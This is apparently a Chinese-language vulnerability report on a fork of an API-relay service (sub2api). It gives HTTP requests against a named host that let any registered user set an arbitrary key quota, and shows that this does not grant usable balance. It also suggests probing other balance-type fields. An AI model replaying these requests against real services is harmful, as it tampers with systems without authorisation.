# sub2api fork POST /api/v1/keys quota 字段客户端可控（非余额）

## 前置条件
- 任意已注册账号（registration_enabled=true，无邮箱验证，纯 API 可注册）
- 普通（非管理员）用户 JWT

## 复现步骤
1. 注册任意账号并登录拿 JWT（Authorization: Bearer <user JWT>）。
2. 创建 key 并塞 quota：
```
POST /api/v1/keys HTTP/1.1
Host: hema.beer
Authorization: Bearer <user JWT>
Content-Type: application/json

{"name":"t2","quota":999999}
```
预期：200，返回 key 对象 quota=999999 原样落库（服务端无权限校验，只做数值校验）。

3. 对照（数值校验存在但只挡非法数值）：
```
POST /api/v1/keys
{"name":"t3","quota":-1}
```
预期：400 "Invalid request: numeric limits must be finite and non-negative"。

4. 更新同样接受 quota 修改：
```
PUT /api/v1/keys/<key_id>
{"name":"t2","quota":...}
```
塞 balance/frozen_balance 字段无效（响应为 None，账号级字段不透传）。

## 关键判据（影响范围）
- quota ≠ 可用余额：用 quota=999999 的 key 打 POST /v1/chat/completions →
  {"code":"INSUFFICIENT_BALANCE","message":"Insufficient account balance"}
- 消费扣的是账号 balance（GET /api/v1/auth/me 可确认 balance=0）。
- 证伪条件：若 quota 可当余额，completions 应返回正常 completion 而非 INSUFFICIENT_BALANCE。实测不成立。

## 结论
此洞不能直接拿到"有余额的 key"；价值在于证明该 fork 对用户可控字段校验松散（quota/balance 类字段需逐一排查），影响限于配额上限篡改。

## 失败常见原因
- 代理环境变量坏 → unset 后直连
- 负数 quota 被数值校验挡住 → 属预期，说明只有访问控制缺失
- 想同时塞 balance → 账号级字段不透传，静默丢弃